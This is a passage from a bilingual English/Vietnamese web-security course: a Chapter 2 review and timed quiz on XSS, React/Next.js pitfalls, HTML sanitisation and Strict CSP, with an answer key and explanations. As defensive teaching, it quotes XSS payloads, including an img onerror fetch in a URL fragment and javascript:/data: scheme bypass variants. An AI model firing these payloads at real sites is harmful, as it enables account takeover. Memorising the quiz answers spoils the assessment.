<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Cross-Site Scripting Prevention Cheat Sheet</span><span class="lc-sub">Reference exact encoding rules per HTML/attribute/URL/JS context, DOM safe sinks, and HTML sanitisation guidance.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Content Security Policy Cheat Sheet</span><span class="lc-sub">Quick refresher on Strict CSP (nonces, hashes, strict-dynamic), base-uri/object-src, and Report-Only rollout.</span></span>
</a>
<a class="link-card" href="https://portswigger.net/web-security/cross-site-scripting" target="_blank" rel="noopener">
  <span class="lc-ico">🔬</span>
  <span class="lc-body"><span class="lc-title">PortSwigger Web Security Academy — XSS</span><span class="lc-sub">Deepen your intuition with interactive browser-side XSS labs covering Stored, Reflected, DOM XSS, and CSP bypasses.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-2-5-lab">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">Review Lab 2.5 — Chapter 2 Lab &amp; Project Milestone 2</span><span class="lc-sub">Re-run the 10-test CampusNotes break-and-fix suite and verify your Milestone 2 XSS &amp; CSP shield.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-3-1-idor">
  <span class="lc-ico">➡️</span>
  <span class="lc-body"><span class="lc-title">Next up: Chapter 3, Lesson 3.1 — IDOR / BOLA: reading someone else's data</span><span class="lc-sub">Move from browser-side XSS to OWASP Top 10's #1 risk: Broken Access Control (A01:2025).</span></span>
</a>
</div>

<div class="ml-vi">
<span class="eyebrow">Chương 2 · Bài 2.6 · Kiểm tra</span>
<h2>Kiểm tra độ vững Chương 2: XSS, React/Next.js, Làm sạch HTML và Strict CSP</h2>
<p class="lead">Tám câu hỏi tình huống đọc mã, rà đường ống làm sạch nội dung và triển khai CSP bám sát toàn bộ Chương 2 (từ Bài 2.1 đến Bài 2.4 và Lab 2.5). Bạn có 12 phút — hãy đọc từng đoạn mã như một lập trình viên senior đang review pull request (yêu cầu gộp mã) của đồng đội trước giờ deploy lên production.</p>

<div class="callout ok">
<p><strong>Mục tiêu: đạt từ 7/8 câu trở lên.</strong> Đề không hỏi học thuộc định nghĩa — mọi câu đều đặt bạn vào tình huống thật ở đồ án nhóm SWP391 hoặc kỳ thực tập (OJT), nơi một "cách vá nửa vời nhìn có vẻ ổn" gãy ngay khi kẻ xấu thử đầu vào lạ. Bốn nhóm bẫy quan trọng nhất khi đi làm và phỏng vấn: tưởng SQL tham số hoá hay cờ <code>HttpOnly</code> chặn được XSS / Session Riding (2.1); tưởng cơ chế tự escape của React bảo vệ cả <code>href="javascript:"</code>, <code>{...props}</code> lẫn JSON-LD lúc SSR (2.2); dùng regex hoặc làm sạch <em>trước khi</em> chuyển Markdown sang HTML / sửa chuỗi HTML sau khi làm sạch (2.3); và dựng CSP yếu chứa <code>'unsafe-inline'</code>, nonce bị lưu cache, thiếu <code>base-uri 'none'</code> hoặc đụng header giữa Nginx và Express (2.4). Nhớ luật đạo đức xuyên suốt khoá: chỉ thử payload XSS trên ứng dụng thử cục bộ <code>127.0.0.1</code> của chính bạn.</p>
</div>

<h3>Tự kiểm trước khi làm</h3>
<p>Trước khi bấm bắt đầu, hãy tự rà xem bạn đã giải thích trôi chảy 6 thói quen cốt lõi sau của Chương 2 bằng lời của mình chưa — mục nào còn mơ hồ, hãy bấm xem lại đúng bài đó trước:</p>
<ul>
<li>Tôi phân biệt được <strong>Stored XSS</strong> (lưu trong CSDL), <strong>Reflected XSS</strong> (dội lại từ đường link) và <strong>DOM-based XSS</strong> (chỉ chạy trên JS trình duyệt, vd <code>location.hash</code> → <code>innerHTML</code>, ẩn khỏi log server và WAF), đồng thời chọn <code>textContent</code> cho chữ thuần — xem lại <a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Bài 2.1</a>.</li>
<li>Tôi giải thích được vì sao SQL tham số hoá chặn SQLi chứ không chặn XSS, và vì sao cookie <code>HttpOnly</code> vẫn để lọt <strong>Session Riding</strong> (mượn phiên: JS chèn vào âm thầm gọi <code>fetch()</code> cùng nguồn gốc kèm phiên đang mở của nạn nhân) — xem lại <a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Bài 2.1</a>.</li>
<li>Tôi hiểu cơ chế tự escape của JSX và <code>$$typeof</code> (dấu hiệu Symbol nội bộ của React chặn object JSON giả mạo thẻ JSX) chỉ bảo vệ chữ thường, và nhận ra 5 cửa thoát hiểm: <code>dangerouslySetInnerHTML</code>, <code>href="javascript:"</code> / <code>router.push</code>, <code>ref.current.innerHTML</code>, trải <code>{...props}</code> chưa kiểm và chuỗi <code>&lt;/script&gt;</code> chưa thoát <code>&#92;u003c</code> trong JSON-LD lúc SSR — xem lại <a href="/courses/web-security/learn?lessonSlug=sec-2-2-react">Bài 2.2</a>.</li>
<li>Tôi biết vì sao kiểm <code>!url.startsWith("javascript:")</code> thủng trước <strong>ký tự điều khiển C0</strong> đầu chuỗi (mã ASCII ẩn 0x00–0x1F), tab chen giữa (<code>java&#92;tscript:</code>), <code>data:</code> hay <code>//evil.example</code>, và biết chuẩn hoá theo chuẩn <strong>WHATWG URL</strong> (chuẩn phân tích URL của trình duyệt) trước khi chỉ cho <code>http:</code>, <code>https:</code>, <code>mailto:</code> hoặc đường dẫn một dấu <code>/</code> — xem lại <a href="/courses/web-security/learn?lessonSlug=sec-2-2-react">Bài 2.2</a>.</li>
<li>Tôi giữ đúng thứ tự <strong>render Markdown sang HTML trước → làm sạch HTML thành phẩm bằng DOMPurify/<code>sanitize-html</code> → không sửa chuỗi sau đó</strong> (bỏ regex), và nhận diện được <strong>mXSS</strong> (HTML qua bộ lọc còn vô hại nhưng bị trình duyệt phân tích lại thành mã chạy được) lẫn <strong>DOM Clobbering</strong> (chèn <code>&lt;a id="APP_CONFIG"&gt;</code> để đè biến toàn cục JS) — xem lại <a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Bài 2.3</a>.</li>
<li>Tôi cấu hình được <strong>Strict CSP</strong> với nonce 128-bit sinh mới mỗi trang (không cache), <code>'strict-dynamic'</code> (cho phép script đã tin cậy tự nạp script con), <code>object-src 'none'</code> và <code>base-uri 'none'</code>, kết hợp <strong>Trusted Types</strong> (cơ chế trình duyệt khoá các điểm ghi DOM nguy hiểm như <code>innerHTML</code>), và triển khai dần qua <code>Report-Only</code> với đúng một chủ sở hữu CSP mỗi route — xem lại <a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Bài 2.4</a>.</li>
</ul>

<h3>Ôn nhanh mạch Chương 2 trong 30 giây</h3>
<p><strong>Liên tưởng đời thường:</strong> hãy hình dung phòng loa thông báo của trường đại học. Lỗ hổng XSS (Cross-Site Scripting — chèn mã kịch bản chạy trên trình duyệt nạn nhân, mã CWE-79, thuộc <strong>A05:2025 Injection</strong>, trước là A03:2021) xảy ra khi mẩu giấy ghi chú ẩn danh của một sinh viên bị phát thanh viên đọc lên loa như mệnh lệnh chính thức của ban giám hiệu — cả hội trường lập tức làm theo. Mọi chốt chặn Chương 2 đều tách rạch ròi mẩu giấy ghi chú với mệnh lệnh chính thức: vách kính mặc định của React/Thymeleaf (2.2), phòng kiểm duyệt bằng bộ phân tích cú pháp thật khi buộc phải cho định dạng giàu HTML/Markdown (2.3), và con dấu mật mã do chính trình duyệt kiểm soát nếu chẳng may có tờ giấy lọt qua cửa trước (2.4).</p>

<div class="lz-flow">
  <div class="lz-step">
    <span class="lz-k">2.1 · 3 Loại XSS</span>
    <span class="lz-t">Lần theo Source → Sink</span>
    <span class="lz-d">Phân biệt Stored, Reflected và DOM XSS. Nhớ <code>HttpOnly</code> không chặn Session Riding; mã hoá đúng ngữ cảnh đầu ra hoặc dùng <code>textContent</code>.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">2.2 · React/Next</span>
    <span class="lz-t">Canh 5 cửa thoát hiểm</span>
    <span class="lz-d">Tin JSX cho chữ thường, không tin cho <code>dangerouslySetInnerHTML</code>, URL ở <code>href</code>/<code>router.push</code>, <code>ref.current.innerHTML</code>, <code>{...props}</code> hay JSON-LD SSR chưa thoát <code>&#92;u003c</code>.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">2.3 · Làm sạch</span>
    <span class="lz-t">Render → Allowlist → Khoá</span>
    <span class="lz-d">Bỏ regex danh sách đen. Chuyển Markdown sang HTML trước, làm sạch bằng DOMPurify / <code>sanitize-html</code> (thẻ tối giản, bỏ <code>id</code>/<code>name</code>, tránh <code>svg</code>/<code>math</code>), không sửa HTML sau đó.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">2.4 · Strict CSP</span>
    <span class="lz-t">Dây an toàn + triển khai dần</span>
    <span class="lz-d">Dùng nonce 128-bit mỗi request (hoặc hash) + <code>'strict-dynamic'</code> + <code>object-src 'none'</code> + <code>base-uri 'none'</code>. Mở <code>Report-Only</code> trước, 1 chủ sở hữu CSP mỗi route, kết hợp Trusted Types và SRI.</span>
  </div>
</div>

<p>Khi review bất kỳ tính năng web nào hiển thị dữ liệu người dùng (trong đồ án xuyên suốt hay lúc đi thực tập OJT), hãy kiểm tra cách 4 tầng phòng thủ Chương 2 xếp chồng lên nhau:</p>

<div class="lz-stack">
  <div class="lz-layer">
    <span class="lz-k">Tầng 1 · Hiển thị an toàn</span>
    <span class="lz-v">Tận dụng cơ chế tự escape của React JSX / Thymeleaf <code>th:text</code> và API DOM an toàn (<code>textContent</code>), tránh nối chuỗi HTML và thuộc tính không có ngoặc kép.</span>
  </div>
  <div class="lz-layer">
    <span class="lz-k">Tầng 2 · Chốt cửa thoát hiểm</span>
    <span class="lz-v">Áp danh sách trắng giao thức theo chuẩn WHATWG URL (chặn <code>javascript:</code>, <code>data:</code>, <code>//</code>, <code>/&#92;</code>), danh sách trắng prop JSX và thoát JSON-LD (<code>&lt;</code> → <code>&#92;u003c</code>).</span>
  </div>
  <div class="lz-layer">
    <span class="lz-k">Tầng 3 · Làm sạch bằng parser</span>
    <span class="lz-v">Khi bắt buộc nhận HTML/Markdown giàu định dạng: render trước, lọc bằng DOMPurify / <code>sanitize-html</code> / OWASP Java HTML Sanitizer bản mới, chặn DOM Clobbering và không sửa sau khi lọc.</span>
  </div>
  <div class="lz-layer">
    <span class="lz-k">Tầng 4 · Dây an toàn trình duyệt</span>
    <span class="lz-v">Bật Strict CSP (nonce mới mỗi trang + <code>'strict-dynamic'</code> + <code>base-uri 'none'</code> + <code>object-src 'none'</code>), Trusted Types, cookie <code>HttpOnly</code>, <code>nosniff</code> và SRI (Subresource Integrity — kiểm mã băm toàn vẹn tài nguyên ngoài) cho script bên thứ ba.</span>
  </div>
</div>

<h3>Ở công ty: một pha review PR thực tế</h3>
<p>Hình dung một sprint lúc bạn đi thực tập OJT khi đồng đội mở pull request thêm tính năng "Đánh giá khoá học bằng Markdown + đường link website tác giả + khối JSON-LD cho SEO" trên ứng dụng Next.js + Express đứng sau Nginx. Chạy trên localhost hiển thị rất đẹp, nhưng kỹ sư senior vẫn chặn gộp mã bằng đúng 3 góp ý gói gọn Chương 2:</p>
<ul>
<li><strong>Cửa thoát hiểm React/Next.js (2.2):</strong> <em>"Đưa <code>reviewer.website</code> qua hàm allowlist chuẩn WHATWG URL dùng chung (chỉ cho <code>http:</code>/<code>https:</code>) thay vì tự kiểm <code>!url.startsWith('javascript:')</code>, và bọc object JSON-LD qua <code>safeJsonLd()</code> để bài đánh giá chứa chuỗi <code>&lt;/script&gt;</code> không phá vỡ thẻ script lúc SSR."</em></li>
<li><strong>Thứ tự làm sạch Markdown (2.3):</strong> <em>"Bạn đang gọi DOMPurify lên chuỗi Markdown thô trước khi chạy <code>marked.parse()</code> rồi sau đó lại thay chuỗi <code>{{VERIFIED}}</code> — hãy đảo lại: chuyển Markdown sang HTML trước, lọc HTML thành phẩm bằng cấu hình khoá chặt (không <code>svg</code>/<code>math</code>/<code>id</code>/<code>name</code>, gắn <code>rel="noopener noreferrer ugc nofollow"</code>), và coi HTML sau lọc là bất biến."</em></li>
<li><strong>Chủ sở hữu CSP &amp; triển khai dần (2.4):</strong> <em>"Không thêm <code>'unsafe-inline'</code> vào Nginx chỉ để tắt lỗi đỏ ở Console, và không gửi CSP tĩnh ở Nginx đè lên CSP nonce của Next.js — để Next.js làm chủ tuyến động với nonce 128-bit mới mỗi request, bổ sung <code>base-uri 'none'</code>, và ngâm ở chế độ <code>Report-Only</code> trước khi bật Enforce."</em></li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<p>Ba câu hỏi XSS &amp; CSP dưới đây xuất hiện rất đều ở phỏng vấn OJT, frontend và backend full-stack — hãy nắm chắc câu trả lời lõi một dòng trước khi diễn giải thêm:</p>
<ul>
<li><strong>"Hệ thống đã bật <code>HttpOnly</code> cho cookie phiên rồi — vì sao XSS vẫn là lỗi nghiêm trọng?"</strong> — <code>HttpOnly</code> chỉ chặn JavaScript chép nguyên chuỗi cookie từ <code>document.cookie</code>; chừng nào tab nạn nhân còn mở, XSS vẫn thực hiện Session Riding (gọi API <code>fetch()</code> cùng nguồn gốc kèm cookie thật), đọc CSRF token trên DOM, ghi lại phím gõ và có thể chiếm tài khoản admin.</li>
<li><strong>"Dự án dùng React và chỉ cho người dùng gõ Markdown chứ không gõ HTML — vậy có an toàn trước XSS chưa?"</strong> — Chưa: React không bảo vệ <code>dangerouslySetInnerHTML</code>, <code>href="javascript:"</code>, <code>ref.current.innerHTML</code>, <code>{...props}</code> hay JSON-LD SSR chưa thoát ký tự; còn Markdown vốn cho phép HTML thô mặc định lẫn link thuần Markdown <code>[nhấn](javascript:...)</code>, nên phải render sang HTML trước rồi lọc bằng parser allowlist như DOMPurify (hoặc render sang cây phần tử React an toàn không cho raw HTML).</li>
<li><strong>"Vì sao các đội hiện đại ưu tiên Strict CSP (nonce + <code>'strict-dynamic'</code>) thay vì danh sách tên miền kiểu <code>script-src 'self' https://cdn.example.com</code>?"</strong> — Danh sách tên miền thường bị vượt qua bằng endpoint JSONP, script gadget trên CDN dùng chung hoặc tệp người dùng tải lên ngay trên <code>'self'</code>; Strict CSP chỉ tin các thẻ script mang nonce 128-bit khó đoán sinh mới mỗi request (kèm <code>object-src 'none'</code> và <code>base-uri 'none'</code>) và tự lan truyền độ tin cậy sang các script do chúng nạp động.</li>
</ul>

<div class="pitfall co-tieu-de">
  <p><strong>Bẫy — tưởng một "lớp bảo mật đơn lẻ" đã che kín toàn bộ chuỗi XSS.</strong> Đa số câu sai trong bài kiểm tra này (và phần lớn lỗ hổng trên web thật) đến từ bốn cảm giác an toàn giả: tin rằng truy vấn SQL tham số hoá hay cờ <code>HttpOnly</code> đã vô hiệu hoá XSS; tin rằng React tự escape cả URL, prop rải <code>{...props}</code> lẫn JSON-LD SSR; tin rằng regex tự viết hoặc làm sạch <em>trước khi</em> render Markdown đã đủ chặn payload; và tin rằng một header CSP chứa <code>'unsafe-inline'</code>, nonce sinh một lần lúc khởi động hay thiếu <code>base-uri 'none'</code> vẫn khoá được mã độc. Luôn lần theo chính xác đường đi từng byte từ dữ liệu người dùng tới bộ phân tích HTML/JS của trình duyệt.</p>
</div>

<div class="note-ct">
  <p><strong>Cách dùng kết quả sau khi nộp bài:</strong> Sai câu nào, hãy mở lại đúng bài dạy tương ứng trong Chương 2 và chạy lại script Node.js khai thác → vá trước khi đi tiếp — Câu 1–2 thuộc <a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Bài 2.1 (Ba loại XSS)</a>, Câu 3–4 thuộc <a href="/courses/web-security/learn?lessonSlug=sec-2-2-react">Bài 2.2 (XSS trong React và Next.js)</a>, Câu 5–6 thuộc <a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Bài 2.3 (Làm sạch HTML và Markdown)</a>, và Câu 7–8 thuộc <a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Bài 2.4 (Content Security Policy)</a>. Mọi câu hỏi ở đây đều có sự cố thật đứng sau — từ Samy Worm trên MySpace (10/2005) và TweetDeck XSS Worm (06/2014), qua lỗi React SSR <code>CVE-2018-6341</code> (08/2018), Next.js <code>next/script</code> <code>CVE-2026-44580</code> (05/2026) và DOMPurify mXSS <code>CVE-2020-26870</code> (09/2020), tới nghiên cứu CSP của Google tại ACM CCS 2016 và sự cố British Airways / Magecart (08–09/2018), cùng các bài học từ một dự án sinh viên thật (luồng URL ký sẵn tải lên R2 từng nhận kiểu tệp HTML/SVG/JS — được phát hiện và tái hiện an toàn trong lab MinIO cục bộ trước khi có khai thác trên production — và việc chuyển khoá API bên thứ ba từ trình duyệt về sau backend proxy giúp giữ chặt <code>connect-src 'self'</code>).</p>
</div>

<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Cross-Site Scripting Prevention Cheat Sheet</span><span class="lc-sub">Tài liệu tra cứu chuẩn của OWASP về quy tắc mã hoá theo từng ngữ cảnh HTML/thuộc tính/URL/JS, DOM sink an toàn và làm sạch HTML.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Content Security Policy Cheat Sheet</span><span class="lc-sub">Ôn nhanh cấu hình Strict CSP (nonce, hash, strict-dynamic), base-uri/object-src và chiến lược triển khai dần với Report-Only.</span></span>
</a>
<a class="link-card" href="https://portswigger.net/web-security/cross-site-scripting" target="_blank" rel="noopener">
  <span class="lc-ico">🔬</span>
  <span class="lc-body"><span class="lc-title">PortSwigger Web Security Academy — XSS</span><span class="lc-sub">Luyện thêm tư duy thực chiến qua bộ phòng lab trình duyệt miễn phí uy tín về Stored, Reflected, DOM XSS và vượt CSP.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-2-5-lab">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">Ôn lại Bài 2.5 — Lab Chương 2 + Mốc dự án 2</span><span class="lc-sub">Chạy lại bộ 10 bài test phá–vá CampusNotes và rà đủ lá chắn XSS &amp; CSP cho Mốc dự án 2 của bạn.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-3-1-idor">
  <span class="lc-ico">➡️</span>
  <span class="lc-body"><span class="lc-title">Bước tiếp: Chương 3, Bài 3.1 — IDOR / BOLA: đọc dữ liệu của người khác</span><span class="lc-sub">Chuyển từ lỗ hổng phía trình duyệt sang nhóm lỗi đứng số 1 của OWASP Top 10: Phân quyền hỏng (A01:2025).</span></span>
</a>
</div>
`,
      quiz: {
        "timeLimitSeconds": 720,
        "questions": [
          {
            "question": "On a room page /rooms/B301, frontend JavaScript runs: const note = decodeURIComponent(location.hash.slice(1)); document.getElementById(\"banner\").innerHTML = note; An attacker shares /rooms/B301#<img src=x onerror=\"fetch('/api/me')\">. Your teammate checks View Page Source and the Nginx + WAF logs, sees only a clean GET /rooms/B301, and claims there is no XSS. Why did both View Page Source and the WAF miss this attack, and what is the root-cause fix?|||Trên trang phòng /rooms/B301, mã JavaScript frontend chạy: const note = decodeURIComponent(location.hash.slice(1)); document.getElementById(\"banner\").innerHTML = note; Kẻ xấu gửi link /rooms/B301#<img src=x onerror=\"fetch('/api/me')\">. Đồng đội mở View Page Source cùng log Nginx + WAF, chỉ thấy request GET /rooms/B301 sạch bong nên kết luận web không bị XSS. Vì sao cả View Page Source lẫn WAF đều bỏ sót đòn tấn công này, và cách vá tận gốc là gì?",
            "options": [
              "Because innerHTML only executes <img> event handlers when the string comes from a database query; serving the banner through an Express route backed by parameterized SQL fixes the bug completely.|||Vì innerHTML chỉ thực thi sự kiện trên thẻ <img> khi chuỗi lấy từ câu truy vấn CSDL; đưa thông báo đó vào một route Express dùng truy vấn SQL tham số hoá sẽ vá triệt để lỗ hổng.",
              "This is DOM-based XSS: #fragment (location.hash) never reaches the server, so server logs, WAFs, and View Page Source stay clean while client JS writes into innerHTML; render plain text with textContent.|||Đây là DOM-based XSS: phần #fragment (location.hash) không gửi lên máy chủ nên log server, WAF và View Page Source đều sạch, trong khi JS đổ vào innerHTML; hãy gán chữ thuần bằng textContent.",
              "The WAF missed it only because the attacker used <img onerror> instead of <script>; adding a server-side Express middleware that strips <script> and onerror from req.originalUrl closes this class of bug.|||WAF bỏ sót chỉ vì kẻ xấu dùng <img onerror> thay cho <script>; thêm middleware Express phía server xoá chuỗi <script> và onerror khỏi req.originalUrl sẽ chặn dứt điểm dạng lỗi này.",
              "Browsers refuse to run onerror payloads from location.hash once session cookies set SameSite=Strict; adding SameSite=Strict on the cookie while keeping banner.innerHTML stops the injected script from running.|||Trình duyệt từ chối chạy payload onerror lấy từ location.hash ngay khi cookie phiên bật cờ SameSite=Strict; chỉ cần thêm SameSite=Strict cho cookie và giữ nguyên banner.innerHTML là mã độc không chạy nữa."
            ],
            "correctIndex": 1,
            "points": 1,
            "explanation": "In DOM-based XSS, both the Source (location.hash) and the Sink (element.innerHTML) live inside browser JavaScript. Browsers never send the URL #fragment over HTTP, so neither Nginx logs nor a server-side WAF ever see the payload, and View Page Source only displays the raw HTML returned before JS ran. Moreover, while HTML5 does not execute <script> tags inserted via innerHTML, event handlers like <img src=x onerror=...> fire immediately. Replacing innerHTML with textContent renders the text safely without HTML parsing.|||Với DOM-based XSS, cả Source (location.hash) lẫn Sink (element.innerHTML) đều nằm trọn trong JavaScript trên trình duyệt. Trình duyệt không bao giờ gửi phần #fragment sau dấu # qua HTTP, nên cả log Nginx lẫn WAF phía server đều không thấy payload, còn View Page Source chỉ hiện mã HTML gốc trước lúc JS chạy. Ngoài ra, dù chuẩn HTML5 không chạy thẻ <script> chèn qua innerHTML, các trình xử lý sự kiện như <img src=x onerror=...> vẫn nổ ngay lập tức. Đổi innerHTML sang textContent sẽ hiển thị văn bản an toàn mà không phân tích HTML."
          },
          {
            "question": "A student forum saves comments with parameterized SQL (INSERT INTO comments (body) VALUES ($1)) and sets session cookies with HttpOnly; Secure; SameSite=Lax. When displaying comments, the server renders <div>${comment.body}</div> without HTML escaping. A teammate argues: \"Parameterized SQL prevents injection and HttpOnly protects the cookie, so the worst case is a harmless alert(1).\" Why is that assessment wrong?|||Một diễn đàn sinh viên lưu bình luận bằng SQL tham số hoá (INSERT INTO comments (body) VALUES ($1)) và gắn cờ HttpOnly; Secure; SameSite=Lax cho cookie phiên. Khi hiển thị, server xuất thẳng <div>${comment.body}</div> không thoát ký tự HTML. Đồng đội bảo: \"SQL tham số hoá đã chặn injection còn HttpOnly đã bảo vệ cookie, nên tệ nhất cũng chỉ hiện hộp thoại alert(1) vô hại.\" Vì sao nhận định này sai?",
            "options": [
              "Parameterized SQL automatically strips <script> and <img> tags before storing text in PostgreSQL, so Stored XSS can only happen if the team accidentally switches to SQLite or MongoDB instead.|||Truy vấn SQL tham số hoá tự động xoá thẻ <script> và <img> trước khi lưu chữ vào PostgreSQL, nên Stored XSS chỉ xảy ra nếu nhóm chuyển nhầm sang dùng SQLite hoặc MongoDB.",
              "The HttpOnly flag still lets browser JavaScript read document.cookie whenever the site runs over HTTPS, so removing the Secure attribute from the cookie header is required to hide the session token.|||Cờ HttpOnly vẫn cho phép JavaScript trên trình duyệt đọc document.cookie mỗi khi web chạy HTTPS, nên phải gỡ bỏ thuộc tính Secure khỏi header cookie thì mới giấu được token phiên.",
              "SameSite=Lax blocks every same-origin fetch() call initiated by JavaScript on the page, so Stored XSS can only alter visible text unless the attacker tricks the victim into opening a second domain.|||SameSite=Lax chặn toàn bộ lệnh fetch() cùng nguồn gốc do JavaScript trong trang gọi ra, nên Stored XSS chỉ sửa được chữ hiển thị trừ khi kẻ xấu lừa nạn nhân mở sang tên miền khác.",
              "SQL parameters preserve the payload. Scripts can act through the session despite HttpOnly, so encode at output.|||Tham số SQL giữ nguyên nội dung. Script vẫn dùng được phiên dù có HttpOnly, nên mã hoá ở đầu ra."
            ],
            "correctIndex": 3,
            "points": 1,
            "explanation": "Parameterized queries preserve whatever characters the user submitted — including <img src=x onerror=\"...\"> — so they stop SQL injection, never Stored XSS. HttpOnly is an essential defence-in-depth control because it stops attackers from exfiltrating the raw cookie string for offline reuse, yet while the victim's tab stays open on the compromised origin, injected JavaScript runs under that origin: it can call authenticated same-origin endpoints via fetch() (Session Riding), read hidden CSRF tokens from the DOM, capture credentials via fake login overlays, or promote an attacker's account if an admin views the comment (Blind Stored XSS). You must HTML-escape untrusted data right at the output context.|||Truy vấn tham số hoá giữ nguyên mọi ký tự người dùng gửi — kể cả <img src=x onerror=\"...\"> — nên chỉ chặn SQL injection chứ không chặn Stored XSS. HttpOnly là lớp phòng thủ chiều sâu rất quan trọng vì nó ngăn kẻ xấu chép nguyên chuỗi cookie mang sang máy khác dùng sau, nhưng chừng nào tab nạn nhân còn mở trên trang bị lỗi, mã JavaScript chèn vào vẫn chạy đúng nguồn gốc đó: nó gọi được API cùng nguồn gốc kèm phiên thật qua fetch() (Session Riding — mượn phiên), đọc CSRF token ẩn trên DOM, vẽ form đăng nhập giả lấy mật khẩu, hoặc nâng quyền kẻ xấu nếu admin mở xem bình luận (Blind Stored XSS). Bắt buộc phải thoát ký tự HTML ngay tại ngữ cảnh đầu ra."
          },
          {
            "question": "In a Next.js + React user profile card, users can save a personal website URL in profile.website. A developer writes <a href={safeUrl(profile.website)}>Website</a> where safeUrl only checks if (url.startsWith(\"javascript:\")) return \"#\"; and also passes query parameters straight into router.push(nextUrl). What is wrong with this guard, and what is the proper fix?|||Trong thẻ hồ sơ Next.js + React, người dùng lưu đường link cá nhân vào profile.website. Lập trình viên viết <a href={safeUrl(profile.website)}>Website</a> với safeUrl chỉ kiểm if (url.startsWith(\"javascript:\")) return \"#\"; và truyền thẳng tham số URL vào router.push(nextUrl). Chốt kiểm này hổng ở đâu và cách vá chuẩn là gì?",
            "options": [
              "HTML escaping ignores javascript:, and startsWith() fails on mixed case, tabs (java\\tscript:), data:, //, and /\\; normalize per WHATWG URL rules and allowlist http:, https:, mailto:, or a single-slash path.|||Thoát HTML không chặn javascript:, còn startsWith() thủng trước chữ hoa-thường, tab (java\\tscript:), data:, // và /\\; hãy chuẩn hoá theo WHATWG URL rồi chỉ cho http:, https:, mailto: hoặc đường dẫn một dấu /.",
              "Upgrading to React 19 eliminates the need for any URL allowlist function, because React 19 automatically validates and blocks unsafe schemes across <a href>, router.push(), window.location, and window.open().|||Nâng cấp lên React 19 sẽ loại bỏ hoàn toàn nhu cầu viết hàm danh sách trắng URL, vì React 19 tự động kiểm tra và chặn mọi giao thức nguy hiểm trên cả <a href>, router.push(), window.location lẫn window.open().",
              "JSX auto-escaping already encodes the colon inside javascript:alert(1) into an HTML entity before rendering the <a> tag, so safeUrl is redundant and the only needed change is adding target=\"_blank\" to the link.|||Cơ chế tự thoát của JSX đã mã hoá dấu hai chấm trong javascript:alert(1) thành thực thể HTML trước khi vẽ thẻ <a>, nên safeUrl là thừa và chỉ cần gắn thêm target=\"_blank\" cho đường link.",
              "Calling url.trim().toLowerCase() before checking !url.startsWith(\"javascript:\") closes every bypass, because browsers never ignore embedded tab/newline characters or normalize /\\evil.example into an external host.|||Chỉ cần gọi url.trim().toLowerCase() trước khi kiểm !url.startsWith(\"javascript:\") là bịt kín mọi lỗ, vì trình duyệt không bao giờ bỏ qua ký tự tab/xuống dòng chen giữa hay biến /\\evil.example thành tên miền ngoài."
            ],
            "correctIndex": 0,
            "points": 1,
            "explanation": "JSX auto-escaping neutralizes HTML metacharacters (<, >, \", '), none of which appear in javascript:alert(1). A naive startsWith(\"javascript:\") blacklist breaks against uppercase/mixed case (JaVaScRiPt:), leading ASCII control chars (C0) or spaces, tabs/CR/LF embedded inside the scheme (java\\tscript:, which browsers strip per the WHATWG URL standard), data: URIs, protocol-relative //evil.example, and /\\evil.example (normalized to //evil.example by browsers). Always strip leading/trailing C0+space, remove tab/LF/CR, parse with new URL(), and allowlist only http:, https:, mailto:, or single-slash relative paths (blocking // and /\\).|||Cơ chế tự thoát của JSX chỉ xử lý ký tự đặc biệt HTML (<, >, \", '), còn javascript:alert(1) không hề chứa chúng. Danh sách đen startsWith(\"javascript:\") vỡ ngay trước chữ hoa-thường lẫn lộn (JaVaScRiPt:), ký tự điều khiển C0 hay dấu cách ở đầu, ký tự tab/CR/LF chen giữa tên giao thức (java\\tscript:, bị trình duyệt tự gỡ bỏ theo chuẩn WHATWG URL), địa chỉ data:, đường dẫn kế thừa giao thức //evil.example và /\\evil.example (bị trình duyệt chuẩn hoá thành //evil.example). Luôn cắt C0 + dấu cách hai đầu, xoá tab/LF/CR, phân tích bằng new URL() rồi áp danh sách trắng chỉ cho http:, https:, mailto: hoặc đường dẫn tương đối một dấu / (chặn // và /\\)."
          },
          {
